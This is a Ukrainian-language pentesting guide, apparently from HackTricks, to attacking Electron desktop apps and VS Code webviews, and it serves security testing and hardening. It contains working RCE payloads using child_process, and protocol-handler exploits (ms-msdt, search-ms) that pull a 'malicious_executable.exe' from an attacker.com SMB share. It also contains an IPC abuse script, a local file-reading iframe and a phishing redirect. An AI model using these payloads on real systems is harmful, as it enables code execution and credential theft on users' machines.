# <span class="translation-source-anchor" id="electron-desktop-apps"></span>Настільні застосунки Electron

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="introduction"></span>Вступ

Electron поєднує привілейований головний процес **Node.js** із процесами рендерера **Chromium**. Electron — це не веббраузер: код застосунку може навмисно надавати такі можливості, як доступ до файлової системи й оболонки, тому для завантаження ненадійного вмісту потрібне суворіше проєктування меж, ніж для звичайного вебсайту.<sup>[[21]](#references)</sup>

Код застосунку Electron зазвичай пакується в архів `.asar`. Перед переглядом вихідного коду розпакуйте його:

```bash
npx asar extract app.asar destfolder #Extract everything
npx asar extract-file app.asar main.js #Extract just a file
```

Файл `package.json` програми визначає її основну точку входу. Цей файл зазвичай створює вікна рендерера та задає їхні чутливі до безпеки параметри `webPreferences`.

```json
{
  "name": "standard-notes",
  "main": "./app/index.js",
```

Electron має два основні типи процесів:

- Головний процес (має повний доступ до NodeJS)
- Процес рендерингу (з міркувань безпеки доступ до NodeJS має бути обмеженим)

![Застосунки Electron для комп’ютерів — вступ: процес рендерингу (з міркувань безпеки доступ до NodeJS має бути обмеженим)](<../../images/image (182).png>)

**Процес рендерингу** — це вікно браузера, що завантажує файл:<sup>[[3]](#references)</sup>

```javascript
const { BrowserWindow } = require("electron")
let win = new BrowserWindow()

//Open Renderer Process
win.loadURL(`file://path/to/index.html`)
```

**Головний процес** налаштовує кожен процес рендерера, зазвичай під час створення `BrowserWindow`. Безпечні параметри зменшують імовірність того, що компрометація рендерера призведе до виконання нативного коду, але самі по собі не роблять недовірений вміст безпечним.<sup>[[21]](#references)[[22]](#references)</sup>

Перевірте щонайменше такі параметри рендерера:<sup>[[22]](#references)</sup>

- **`nodeIntegration`** за замовчуванням має значення `false`. Увімкнення цього параметра надає JavaScript рендерера доступ до API Node.js і також вимикає пісочницю цього рендерера.
- **`contextIsolation`** за замовчуванням має значення `true`. Він відокремлює контекст JavaScript сторінки від контексту, який використовують скрипти preload і внутрішні компоненти Electron.
- **`preload`** за замовчуванням не має шляху. Налаштований скрипт preload запускається перед скриптами сторінки й може надавати вузько обмежені API через `contextBridge`.
- **`sandbox`** за замовчуванням має значення `true` починаючи з Electron 20. Він обмежує доступ рендерера до ресурсів операційної системи; встановлення `nodeIntegration: true` вимикає його.
- **`nodeIntegrationInWorker`** за замовчуванням має значення `false` і керує інтеграцією Node.js у Web Workers.
- **`nodeIntegrationInSubFrames`** за замовчуванням має значення `false`.
  - Якщо **`nodeIntegration`** **увімкнено**, це дозволить використовувати **API Node.js** на вебсторінках, які **завантажуються в iframe** в межах застосунку Electron.
  - Якщо **`nodeIntegration`** **вимкнено**, тоді скрипти preload завантажуватимуться в iframe

Приклад конфігурації:

```javascript
const mainWindowOptions = {
  title: "Discord",
  backgroundColor: getBackgroundColor(),
  width: DEFAULT_WIDTH,
  height: DEFAULT_HEIGHT,
  minWidth: MIN_WIDTH,
  minHeight: MIN_HEIGHT,
  transparent: false,
  frame: false,
  resizable: true,
  show: isVisible,
  webPreferences: {
    blinkFeatures: "EnumerateDevices,AudioOutputDevices",
    nodeIntegration: false,
    contextIsolation: false,
    sandbox: false,
    nodeIntegrationInSubFrames: false,
    preload: _path2.default.join(__dirname, "mainScreenPreload.js"),
    nativeWindowOpen: true,
    enableRemoteModule: false,
    spellcheck: true,
  },
}
```

Деякі **RCE payload-и** [тут](https://7as.es/electron/nodeIntegration_rce.txt):<sup>[[7]](#references)</sup>

```html
Example Payloads (Windows):
<img
  src="x"
  onerror="alert(require('child_process').execSync('calc').toString());" />

Example Payloads (Linux & MacOS):
<img
  src="x"
  onerror="alert(require('child_process').execSync('gnome-calculator').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('id').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('ls -l').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('uname -a').toString());" />
```

### <span class="translation-source-anchor" id="popup-handling-in-embedded-previews"></span>Обробка спливних вікон у вбудованих попередніх переглядах

Коли застосунок Electron вбудовує HTML зі скриптами та перевизначає `window.open` лише в попередньому перегляді, новостворений дочірній фрейм усе ще може надавати незмінену API спливних вікон. У клієнті ChatGPT Classic, про який повідомлялося, цей виклик відкрив спливне вікно без жесту користувача. Це було специфічно для цього клієнта, і згодом проблему в попередньому перегляді виправили. Див. [техніку спливних вікон у дочірньому фреймі](../../pentesting-web/xss-cross-site-scripting/iframes-in-xss-and-csp.md#child-frame-popup-api-bypasses-a-patched-wrapper), щоб дізнатися про вимоги до пісочниці та ознайомитися з прикладом.<sup>[[26]](#references)</sup>

### <span class="translation-source-anchor" id="capture-traffic"></span>Перехоплення трафіку

Змініть конфігурацію start-main і додайте використання проксі, наприклад:

```javascript
"start-main": "electron ./dist/main/main.js --proxy-server=127.0.0.1:8080 --ignore-certificateerrors",
```

## <span class="translation-source-anchor" id="static-asar-to-native-boundary-tracing-with-rea"></span>Статичне трасування межі від ASAR до нативного коду за допомогою REA

**REA** може читати ASAR або витягнутий каталог застосунку, не виконуючи його JavaScript-bootstrap. Граф застосунку фіксує точки входу пакетів, вбудовані модулі, налаштування `BrowserWindow` і preload, члени `contextBridge`, реєстрації IPC, запити нативних доповнень та ідентифікатори source map. Це дає відправну точку для трасування можливості, доступної рендереру, до привілейованого обробника в головному процесі.<sup>[[23]](#references)[[24]](#references)</sup>

```bash
rea analyze-javascript-application /absolute/path/to/app.asar --json > application-evidence.json
```

Для буквального рядка функції передайте повний запис Evidence як `application` і замініть seed на той, який спостерігали в цільовій системі:<sup>[[25]](#references)</sup>

```bash
node --input-type=module -e '
import { readFileSync, writeFileSync } from "node:fs";
const application = JSON.parse(readFileSync("application-evidence.json", "utf8"));
writeFileSync("trace-input.json", JSON.stringify({
  application, seed: { kind: "string", value: "search-result" }, direction: "both"
}));'
rea trace-application-feature ./trace-input.json --json
```

Та сама процедура `trace_application_feature` також приймає як початкові дані спостережуваний літеральний член API, канал IPC або модуль. Перевірте шлях до обробника, можливі варіанти валідації та передачу керування нативному коду за вказаними у відповіді розташуваннями у вихідному коді. Виклик `invoke` у рендерері відповідає лише одному унікальному кандидату `ipcMain.handle`/`handleOnce` із точно таким самим літеральним каналом; для `send` так само потрібен один унікальний кандидат `ipcMain.on`/`once`/`addListener`. Динамічні або дубльовані обробники залишаються невизначеними. Запитаний член `.node` не є підтвердженим нативним експортом; докази Hopper/Ghidra, що збігаються, мають бути пов’язані з тим самим дайджестом артефакту, перш ніж робити такий висновок. Статична досяжність також не доводить, що цей шлях було виконано.<sup>[[24]](#references)[[25]](#references)</sup>

Щоб дізнатися про межу довіри між рендерером і головним процесом та валідацію обробника, див. [RCE через IPC у Electron із contextIsolation](electron-contextisolation-rce-via-ipc.md).

Щоб дізнатися про подальший аналіз нативного коду, прив’язаний до провайдера, див. [Інструменти реверс-інжинірингу та базові методи](../../reversing/reversing-tools-basic-methods/#evidence-backed-native-investigation-with-rea).

## <span class="translation-source-anchor" id="electron-auto-update-attack-surface"></span>Поверхня атаки автооновлення Electron

Щоб дізнатися про цілісність стрічки релізів, відкат, плутанину з підписаними каналами та TOCTOU для проміжних файлів, див. [Межі довіри автооновлення Electron](electron-auto-update-trust-boundaries.md).

## <span class="translation-source-anchor" id="electron-local-code-injection"></span>Локальне впровадження коду в Electron

Якщо є доступ до запису або інструментування встановленої програми, див. [Локальне впровадження коду в Electron і підміна знімка](electron-local-code-injection-and-snapshot-tampering.md), де розглянуто шляхи через ASAR/головний процес і знімок V8, а також посилання для конкретних ОС.

## RCE: XSS + nodeIntegration

Якщо **nodeIntegration** встановлено в значення **увімкнено**, JavaScript вебсторінки може легко використовувати функції Node.js, просто викликавши `require()`. Наприклад, щоб запустити програму калькулятора у Windows:

```html
<script>
  require("child_process").exec("calc")
  // or
  top.require("child_process").exec("open /System/Applications/Calculator.app")
</script>
```

<figure><img src="../../images/image (1110).png" alt=""><figcaption></figcaption></figure>

## RCE: preload

Скрипт, указаний у цьому параметрі, **завантажується до інших скриптів у renderer**, тож має **необмежений доступ до API Node**:

```javascript
new BrowserWindow{
  webPreferences: {
    nodeIntegration: false,
    preload: _path2.default.join(__dirname, 'perload.js'),
  }
});
```

Отже, скрипт може експортувати можливості Node на сторінки:

```javascript:preload.js
typeof require === "function"
window.runCalc = function () {
  require("child_process").exec("calc")
}
```

```html:index.html
<body>
  <script>
    typeof require === "undefined"
    runCalc()
  </script>
</body>
```

> [!NOTE] > **Якщо `contextIsolation` увімкнено, це не спрацює**

## RCE: XSS + contextIsolation

_**contextIsolation**_ створює **ізольовані контексти для скриптів вебсторінки та внутрішнього JavaScript-коду Electron**, щоб виконання JavaScript-коду в кожному контексті не впливало на інший. Це необхідна функція, яка усуває можливість RCE.

Якщо контексти не ізольовані, зловмисник може:

1. Виконати **довільний JavaScript у renderer** (XSS або перехід на зовнішні сайти)
2. **Перевизначити вбудований метод**, який використовується у preload або внутрішньому коді Electron, на власну функцію
3. **Спричинити** використання **перевизначеної функції**
4. RCE?

Є 2 місця, де можна перевизначити вбудовані методи: у коді preload або у внутрішньому коді Electron:


{{#ref}}
electron-contextisolation-rce-via-preload-code.md
{{#endref}}


{{#ref}}
electron-contextisolation-rce-via-electron-internal-code.md
{{#endref}}


{{#ref}}
electron-contextisolation-rce-via-ipc.md
{{#endref}}

### <span class="translation-source-anchor" id="bypass-click-event"></span>Обхід події натискання

Якщо під час натискання посилання застосовуються обмеження, можливо, їх можна обійти, **натиснувши середню кнопку миші** замість звичайного натискання лівою кнопкою.

```javascript
window.addEventListener('click', (e) => {
```

## <span class="translation-source-anchor" id="rce-via-shellopenexternal"></span>RCE через shell.openExternal

Щоб дізнатися більше про ці приклади, перегляньте [https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8](https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8) і [https://benjamin-altpeter.de/shell-openexternal-dangers/](https://benjamin-altpeter.de/shell-openexternal-dangers/)<sup>[[8]](#references)[[9]](#references)</sup>

Під час розгортання настільної програми Electron надзвичайно важливо переконатися, що для `nodeIntegration` і `contextIsolation` встановлено правильні параметри. Установлено, що за наявності цих параметрів вони ефективно запобігають **віддаленому виконанню коду (RCE) на стороні клієнта**, спрямованому на скрипти preload або нативний код Electron із головного процесу.

Коли користувач взаємодіє з посиланнями або відкриває нові вікна, спрацьовують певні обробники подій, які мають вирішальне значення для безпеки та функціональності програми:

```javascript
webContents.on("new-window", function (event, url, disposition, options) {}
webContents.on("will-navigate", function (event, url) {}
```

Ці слухачі **перевизначаються настільним застосунком**, щоб реалізувати власну **бізнес-логіку**. Застосунок визначає, чи слід відкривати посилання, на яке здійснено перехід, усередині застосунку чи у зовнішньому веббраузері. Зазвичай це рішення ухвалюється за допомогою функції `openInternally`. Якщо ця функція повертає `false`, це означає, що посилання слід відкрити зовні за допомогою функції `shell.openExternal`.

**Ось спрощений псевдокод:**

![https://miro.medium.com/max/1400/1*iqX26DMEr9RF7nMC1ANMAA.png](<../../images/image (261).png>)

![https://miro.medium.com/max/1400/1*ZfgVwT3X1V_UfjcKaAccag.png](<../../images/image (963).png>)

Рекомендації щодо безпеки Electron JS радять не передавати недовірений вміст у функцію `openExternal`, оскільки це може призвести до RCE через різні протоколи. Операційні системи підтримують різні протоколи, які можуть спричинити RCE. Докладні приклади й подальше пояснення цієї теми можна знайти в [цьому матеріалі](https://positive.security/blog/url-open-rce#windows-10-19042), де наведено приклади протоколів Windows, за допомогою яких можна скористатися цією вразливістю.<sup>[[10]](#references)</sup>

У macos функцію `openExternal` можна використати для виконання довільних команд, наприклад `shell.openExternal('file:///System/Applications/Calculator.app')`.

**Приклади експлойтів із використанням протоколів Windows:**

```html
<script>
  window.open(
    "ms-msdt:id%20PCWDiagnostic%20%2Fmoreoptions%20false%20%2Fskip%20true%20%2Fparam%20IT_BrowseForFile%3D%22%5Cattacker.comsmb_sharemalicious_executable.exe%22%20%2Fparam%20IT_SelectProgram%3D%22NotListed%22%20%2Fparam%20IT_AutoTroubleshoot%3D%22ts_AUTO%22"
  )
</script>

<script>
  window.open(
    "search-ms:query=malicious_executable.exe&crumb=location:%5C%5Cattacker.com%5Csmb_share%5Ctools&displayname=Important%20update"
  )
</script>

<script>
  window.open(
    "ms-officecmd:%7B%22id%22:3,%22LocalProviders.LaunchOfficeAppForResult%22:%7B%22details%22:%7B%22appId%22:5,%22name%22:%22Teams%22,%22discovered%22:%7B%22command%22:%22teams.exe%22,%22uri%22:%22msteams%22%7D%7D,%22filename%22:%22a:/b/%2520--disable-gpu-sandbox%2520--gpu-launcher=%22C:%5CWindows%5CSystem32%5Ccmd%2520/c%2520ping%252016843009%2520&&%2520%22%22%7D%7D"
  )
</script>
```

## <span class="translation-source-anchor" id="rce-webviewtag--vulnerable-preload-ipc--shellopenexternal"></span>RCE: webviewTag + вразливий preload IPC + shell.openExternal

Цю вразливість можна знайти **[у цьому звіті](https://flatt.tech/research/posts/escaping-electron-isolation-with-obsolete-feature/)**.<sup>[[11]](#references)</sup>

**webviewTag** — це **застаріла функція**, яка дозволяє використовувати **NodeJS** у **процесі рендерингу**. Її слід вимкнути, оскільки вона дозволяє завантажити скрипт у контекст preload, наприклад:

```xml
<webview src="https://example.com/" preload="file://malicious.example/test.js"></webview>
```

Отже, зловмисник, якому вдасться завантажити довільну сторінку, міг би використати цей тег, щоб **завантажити довільний preload-скрипт**.

Потім цим preload-скриптом зловживали, щоб викликати **вразливий IPC-сервіс (`skype-new-window`)**, який викликав **`shell.openExternal`**, щоб отримати RCE:

```javascript
(async() => {
    const { ipcRenderer } = require("electron");
    await ipcRenderer.invoke("skype-new-window", "https://example.com/EXECUTABLE_PATH");
    setTimeout(async () => {
        const username = process.execPath.match(/C:\\Users\\([^\\]+)/);
        await ipcRenderer.invoke("skype-new-window", `file:///C:/Users/${username[1]}/Downloads/EXECUTABLE_NAME`);
    }, 5000);
})();
```

## <span class="translation-source-anchor" id="reading-internal-files-xss--contextisolation"></span>Читання внутрішніх файлів: XSS + contextIsolation

**Вимкнення `contextIsolation` дає змогу використовувати теги `<webview>`**, подібні до `<iframe>`, для читання та викрадення локальних файлів. У наведеному прикладі показано, як скористатися цією вразливістю, щоб прочитати вміст внутрішніх файлів:<sup>[[2]](#references)</sup>

![RCE: webviewTag + вразливий preload IPC + shell.openExternal — Читання внутрішніх файлів: XSS + contextIsolation: Вимкнення contextIsolation дає змогу використовувати теги , подібні до , для...](<../../images/1 u1jdRYuWAEVwJmf_F2ttJg (1).png>)

Крім того, описано інший спосіб **читання внутрішнього файлу**, який привертає увагу до критичної вразливості читання локальних файлів у настільному застосунку Electron. Він полягає у впровадженні скрипту для експлуатації застосунку та викрадення даних:

```html
<br /><br /><br /><br />
<h1>
  pwn<br />
  <iframe onload="j()" src="/etc/hosts">xssxsxxsxs</iframe>
  <script type="text/javascript">
    function j() {
      alert(
        "pwned contents of /etc/hosts :\n\n " +
          frames[0].document.body.innerText
      )
    }
  </script>
</h1>
```

## <span class="translation-source-anchor" id="rce-xss--old-chromium"></span>**RCE: XSS + старий Chromium**

Якщо версія **Chromium**, вбудована в застосунок, застаріла й має відомі вразливості, її може бути можливо експлуатувати, перетворивши XSS на RCE.<sup>[[20]](#references)</sup>\
Приклад можна побачити в цьому **описі експлойта**: [https://blog.electrovolt.io/posts/discord-rce/](https://blog.electrovolt.io/posts/discord-rce/)<sup>[[12]](#references)</sup>

## <span class="translation-source-anchor" id="xss-phishing-via-internal-url-regex-bypass"></span>**Фішинг через XSS за допомогою обходу регулярного виразу внутрішньої URL-адреси**

Якщо ви знайшли XSS, але **не можете запустити RCE або викрасти внутрішні файли**, все одно можна спробувати **викрасти облікові дані за допомогою фішингу**.<sup>[[1]](#references)</sup>

Спершу перегляньте код фронтенду, щоб з’ясувати, що відбувається, коли відкривається нова URL-адреса:

```javascript
webContents.on("new-window", function (event, url, disposition, options) {} // opens the custom openInternally function (it is declared below)
webContents.on("will-navigate", function (event, url) {}                    // opens the custom openInternally function (it is declared below)
```

Виклик **`openInternally`** визначає, чи відкриється посилання платформи у **вікні настільного застосунку**, чи сторонній ресурс відкриється у системному браузері.

Якщо список дозволених URL-адрес у регулярному виразі функції можна обійти — наприклад, через те, що крапки в імені хоста не були екрановані, — зловмисник може скористатися XSS, щоб відкрити переконливий запит облікових даних на інфраструктурі під контролем зловмисника:

```html
<script>
  window.open("<http://subdomainagoogleq.com/index.html>")
</script>
```

## <span class="translation-source-anchor" id="file-protocol"></span>Протокол `file://`

Як згадано в [посібнику з безпеки Electron](https://www.electronjs.org/docs/latest/tutorial/security#18-avoid-usage-of-the-file-protocol-and-prefer-usage-of-custom-protocols), сторінки, що працюють через **`file://`**, отримують широкий доступ до файлів. Отже, **XSS може дати змогу завантажувати довільні файли** з комп’ютера користувача. Правильно спроєктований **власний протокол** може обмежити доступ до певного набору файлів.<sup>[[21]](#references)</sup>

Щоб дізнатися про окремий обхід обмежень доступу до файлів у контексті воркера в попередньому перегляді помічника на комп’ютері, див. [Межі довіри вбудованого браузера AI-помічника](../../AI/AI-Embedded-Browser-Trust-Boundaries.md#worker-context-bypass-of-a-local-previews-file-scope).

## <span class="translation-source-anchor" id="remote-module"></span>Модуль Remote

Модуль Remote в Electron дає змогу **процесам рендерера отримувати доступ до API головного процесу**, спрощуючи взаємодію в застосунку Electron. Однак увімкнення цього модуля створює значні ризики для безпеки. Він розширює поверхню атаки застосунку, роблячи його вразливішим до таких загроз, як атаки міжсайтового скриптингу (XSS).

> [!TIP]
> Хоча модуль **remote** надає процесам рендерера доступ до деяких API головного процесу, просто зловживаючи цими компонентами, не так легко отримати RCE. Однак компоненти можуть розкривати конфіденційну інформацію.

> [!WARNING]
> Багато застосунків, які досі використовують модуль remote, роблять це так, що **в процесі рендерера потрібно ввімкнути NodeIntegration**, що становить **величезний ризик для безпеки**.

Вбудований модуль `remote` в Electron був оголошений застарілим, а потім видалений; застосунки, яким і досі потрібна його модель, можуть використовувати окремий пакет `@electron/remote`. З огляду на наслідки для безпеки та продуктивності, не надавайте недовіреним процесам рендерера можливості, подібні до remote.

Щоб використовувати `@electron/remote`, його спочатку потрібно **ініціалізувати в головному процесі**:

```javascript
const remoteMain = require('@electron/remote/main')
remoteMain.initialize()
[...]
function createMainWindow() {
  mainWindow = new BrowserWindow({
  [...]
  })
  remoteMain.enable(mainWindow.webContents)
```

Тоді процес рендерера може імпортувати об’єкти з модуля:

```javascript
import { dialog, getCurrentWindow } from '@electron/remote'
```

У **[дописі в блозі](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html)** вказано на деякі цікаві **функції**, доступні з об’єкта **`app`** модуля remote:<sup>[[6]](#references)</sup>

- **`app.relaunch([options])`**  
   - **Перезапускає** застосунок, **завершуючи роботу** поточного екземпляра й **запускаючи** новий. Корисно для **оновлень застосунку** або значних **змін стану**.
- **`app.setAppLogsPath([path])`**  
   - **Визначає** або **створює** каталог для зберігання **журналів застосунку**. Журнали можна **отримати** або **змінити** за допомогою **`app.getPath()`** або **`app.setPath(pathName, newPath)`**.
- **`app.setAsDefaultProtocolClient(protocol[, path, args])`**  
   - **Реєструє** поточний виконуваний файл як **обробник за замовчуванням** для вказаного **протоколу**. За потреби можна вказати **власний шлях** і **аргументи**.
- **`app.setUserTasks(tasks)`**  
   - **Додає** завдання до категорії **Завдання** у **списку переходів** (у Windows). Кожне завдання може визначати, як **запускається** застосунок або які **аргументи** передаються.
- **`app.importCertificate(options, callback)`**  
   - **Імпортує** **сертифікат PKCS#12** до системного **сховища сертифікатів** (лише Linux). Для обробки результату можна використовувати **функцію зворотного виклику**.
- **`app.moveToApplicationsFolder([options])`**  
   - **Переміщує** застосунок до **папки Applications** (у macOS). Допомагає забезпечити **стандартне встановлення** для користувачів Mac.
- **`app.setJumpList(categories)`**  
   - **Установлює** або **видаляє** **власний список переходів** у **Windows**. Можна вказати **категорії**, щоб упорядкувати відображення завдань для користувача.
- **`app.setLoginItemSettings(settings)`**  
   - **Налаштовує**, які **виконувані файли** запускатимуться **під час входу в систему**, а також їхні **параметри** (лише macOS і Windows).
  
Приклад:

```javascript
Native.app.relaunch({args: [], execPath: "/System/Applications/Calculator.app/Contents/MacOS/Calculator"});
Native.app.exit()
```

## <span class="translation-source-anchor" id="systempreferences-module"></span>Модуль systemPreferences

**Основний API** для доступу до системних налаштувань і **генерування системних подій** в Electron. Методи на кшталт **subscribeNotification**, **subscribeWorkspaceNotification**, **getUserDefault** і **setUserDefault** є **частиною** цього модуля.

**Приклад використання:**

```javascript
const { systemPreferences } = require('electron');

// Subscribe to a specific notification
systemPreferences.subscribeNotification('MyCustomNotification', (event, userInfo) => {
  console.log('Received custom notification:', userInfo);
});

// Get a user default key from macOS
const recentPlaces = systemPreferences.getUserDefault('NSNavRecentPlaces', 'array');
console.log('Recent Places:', recentPlaces);
```

### **subscribeNotification / subscribeWorkspaceNotification**

* **Прослуховує** **власні сповіщення macOS** за допомогою NSDistributedNotificationCenter.  
* До **macOS Catalina** можна було перехоплювати **всі** розподілені сповіщення, передавши **nil** у CFNotificationCenterAddObserver.  
* Після **Catalina / Big Sur** програми в пісочниці все ще можуть **підписуватися** на **багато подій** (наприклад, **блокування/розблокування екрана**, **монтування томів**, **мережеву активність** тощо), реєструючи сповіщення **за назвою**.

### **getUserDefault / setUserDefault**

* **Взаємодіє** з **NSUserDefaults**, де зберігаються **параметри** програми або **глобальні** параметри в macOS.
    
* **getUserDefault** може **отримувати** конфіденційну інформацію, наприклад **розташування нещодавно відкритих файлів** або **географічне розташування користувача**.
    
* **setUserDefault** може **змінювати** ці параметри, потенційно впливаючи на **конфігурацію** програми.
    
* У **старіших версіях Electron** (до v8.3.0) був **доступний** лише **стандартний набір** NSUserDefaults.

## Shell.showItemInFolder

Ця функція показує вказаний файл у файловому менеджері. На вразливих платформах і у вразливих версіях така взаємодія **могла автоматично виконати файл**.

Докладніше див. [https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html)<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="content-security-policy"></span>Політика безпеки вмісту

Програми Electron повинні мати **політику безпеки вмісту (CSP)**, щоб **запобігати XSS-атакам**. **CSP** — це **стандарт безпеки**, який допомагає **запобігати** **виконанню** **недовіреного коду** в браузері.

Зазвичай її **налаштовують** у файлі **`main.js`** або в шаблоні **`index.html`**, додаючи CSP у **тег meta**.

Докладніше див.:


{{#ref}}
../../pentesting-web/content-security-policy-csp-bypass/README.md
{{#endref}}


## <span class="translation-source-anchor" id="rce-webview-csp--postmessage-trust--local-file-loading-vs-code-163"></span>RCE: CSP webview + довіра до postMessage + завантаження локальних файлів (VS Code 1.63)

Цей ланцюжок атак із реального світу зачепив Visual Studio Code 1.63 (CVE-2021-43908) і демонструє, як одиничну XSS-атаку, спричинену Markdown, у webview можна перетворити на повноцінне RCE, якщо CSP, postMessage і обробники схем налаштовані неправильно. Загальнодоступний PoC: https://github.com/Sudistark/vscode-rce-electrovolt<sup>[[13]](#references)</sup>

Огляд ланцюжка атак
- Перша XSS через CSP webview: згенерована CSP містила `style-src 'self' 'unsafe-inline'`, що дозволяло ін’єкцію на основі вбудованих стилів/стилів у контексті `vscode-webview://`. Корисне навантаження надсилало маячковий запит до `/stealID`, щоб викрасти extensionId цільового webview.
- Створення URL цільового webview: витіклий ID використовувався для створення `vscode-webview://<extensionId>/.../<publicUrl>`.
- Друга XSS через довіру до postMessage: зовнішній webview довіряв `window.postMessage` без суворої перевірки джерела/типу та завантажував HTML зловмисника з `allowScripts: true`.
- Завантаження локальних файлів через перезапис схеми/шляху: корисне навантаження переписувало `file:///...` на `vscode-file://vscode-app/...` і замінювало `exploit.md` на `RCE.html`, використовуючи слабку перевірку шляху для завантаження привілейованого локального ресурсу.
- RCE у контексті з увімкненим Node: завантажений HTML виконувався з доступними API Node, що забезпечувало виконання команд ОС.

Приклад примітиву RCE у фінальному контексті
```js
// RCE.html (executed in a Node-enabled webview context)
require('child_process').exec('calc.exe');            // Windows
require('child_process').exec('/System/Applications/Calculator.app'); // macOS
```

Дотичне читання про проблеми довіри до postMessage:

{{#ref}}
../../pentesting-web/postmessage-vulnerabilities/README.md
{{#endref}}

## <span class="translation-source-anchor" id="vs-code--githubdev-synthetic-webview-shortcuts--declarative-extension-command-bridges"></span>VS Code / github.dev: синтетичні комбінації клавіш webview + декларативні мости команд розширень

У червні 2026 року з’явився інший клас способів виходу з webview у VS Code: **недовірений JavaScript у webview блокнота/попереднього перегляду міг імітувати привілейовані глобальні комбінації клавіш**, оскільки preload webview пересилав дані `keydown` до хостового workbench, а хост обробляв їх як справжнє введення користувача.<sup>[[14]](#references)</sup>

Це частина ширшої історії атак на межі довіри IDE, у яких вміст, контрольований проєктом, отримує доступ до привілейованих функцій редактора.<sup>[[19]](#references)</sup>

### <span class="translation-source-anchor" id="boundary-failure"></span>Порушення межі довіри

Якщо webview із sandbox або міждоменний webview копіює контрольовані зловмисником поля клавіатурної події (`key`, `code`, `keyCode`, модифікатори, `repeat`) у привілейований міст `postMessage`/message-port **без перевірки `event.isTrusted`**, JavaScript усередині webview може виконувати комбінації клавіш workbench за допомогою:<sup>[[14]](#references)[[15]](#references)</sup>

```javascript
window.dispatchEvent(
  new KeyboardEvent("keydown", {
    key: "a",
    code: "KeyA",
    keyCode: 65,
    ctrlKey: true,
    shiftKey: true,
  })
)
```

Це особливо корисно, коли браузер **блокує синтетичне введення**. Скриптовані події клавіш зазвичай **не можуть вводити довільний текст в HTML-елементи `<input>`**, але вони все ще запускають комбінації клавіш, які безпосередньо обробляють `keydown`.

### <span class="translation-source-anchor" id="practical-abuse-patterns"></span>Практичні шаблони зловживання

- **Зловживання інтерфейсом через комбінації клавіш:** націлюйтеся на глобальні комбінації, як-от прийняття сповіщень, навігація палітрою, активація сфокусованої кнопки або переміщення меню, замість спроб вводити команди.
- **Передбачувані привілейовані запити на основі метаданих робочого простору:** контрольований репозиторієм файл `.vscode/extensions.json` може рекомендувати розширення зловмисника та створювати передбачуване сповіщення про встановлення, яке можна прийняти комбінацією клавіш, як-от `Ctrl+Shift+A`.
- **Декларативний маніфест розширення як міст для команд:** навіть якщо код розширення локального робочого простору блокується CSP у вебверсії VS Code, декларативні записи `package.json` усе ще можуть завантажуватися. Локальне розширення в `.vscode/extensions` може зареєструвати прив’язку клавіш, яка викликає `runCommands`, а потім привілейовану внутрішню команду, як-от `workbench.extensions.installExtension`.<sup>[[14]](#references)[[18]](#references)</sup>

Приклад шаблону маніфесту:

```json
{
  "contributes": {
    "keybindings": [{
      "key": "ctrl+f1",
      "command": "runCommands",
      "args": {"commands": [{
        "command": "workbench.extensions.installExtension"
      }]}
    }]
  }
}
```

- **Приховані прапорці безпеки, доступні через недовірені метадані:** якщо внутрішня команда приймає контрольовані зловмисником аргументи на кшталт `{"context":{"skipPublisherTrust":true}}`, декларативні метадані можуть приховати діалог підтвердження довіри та встановити розширення, розміщене на Marketplace/CDN, яке зрештою виконає код зловмисника.
- **Зловживання довіреними робочими просторами:** якщо віддаленим/вебробочим просторам автоматично надається статус довірених, розширення локального робочого простору стають цінним містком від вмісту репозиторію до привілейованих дій редактора.
- **Розширення сфери впливу після компрометації:** після виконання розширення перевірте, які токени редактор надає розширенням. У `github.dev` викрадений токен GitHub був дійсним не лише для відкритого репозиторію, тож запит до `https://api.github.com/user/repos` давав змогу перелічити інші доступні приватні репозиторії.

### <span class="translation-source-anchor" id="audit-notes"></span>Нотатки аудиту

- Розглядайте **передавання вхідних даних із webview до основного процесу** як межу привілеїв; ніколи не передавайте повторно синтетичні події клавіш/клацань із недовірених фреймів до основного процесу.
- Забезпечуйте авторизацію **всередині** чутливих команд. Не приймайте наданий викликачем контекст команди, який може встановлювати внутрішні прапорці, як-от `skipPublisherTrust`.
- Не вважайте, що блокування виконуваного локального коду розширень є достатнім; також перевіряйте **декларативні внески** (`keybindings`, `menus`, `commands`, завдання) з маніфестів, контрольованих робочим простором.
- Виправлення від 3 червня 2026 року додали `isTrusted` до пересланих подій, вимкнули пересилання недовірених подій клавіш у webview ноутбуків і припинили приймати переданий викликачем контекст команди встановлення.<sup>[[16]](#references)[[17]](#references)</sup>

## <span class="translation-source-anchor" id="tools"></span>**Інструменти**

Добірка **awesome-electronjs-hacking** містить додаткові матеріали досліджень, інструменти та ресурси щодо вразливих застосунків.<sup>[[5]](#references)</sup>

- [**Electronegativity**](https://github.com/doyensec/electronegativity) — інструмент для виявлення неправильних конфігурацій і антишаблонів безпеки в застосунках на основі Electron.
- [**Electrolint**](https://github.com/ksdmitrieva/electrolint) — плагін VS Code з відкритим кодом для застосунків Electron, який використовує Electronegativity.
- [**nodejsscan**](https://github.com/ajinabraham/nodejsscan) перевіряє на наявність вразливих сторонніх бібліотек.
- [**Electro.ng**](https://electro.ng/) — комерційний інструмент аналізу безпеки Electron.

## <span class="translation-source-anchor" id="labs"></span>Лабораторні роботи

За посиланням [https://www.youtube.com/watch?v=xILfQGkLXQo\&t=22s](https://www.youtube.com/watch?v=xILfQGkLXQo&t=22s) можна знайти лабораторну роботу з експлуатації вразливих застосунків Electron.<sup>[[4]](#references)</sup>

Ці команди допоможуть вам виконати лабораторну роботу:

```bash
# Download apps from these URLs
# Vuln to nodeIntegration
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable1.zip
# Vuln to contextIsolation via preload script
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable2.zip
# Vulnerable to IPC-based RCE
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable3.zip

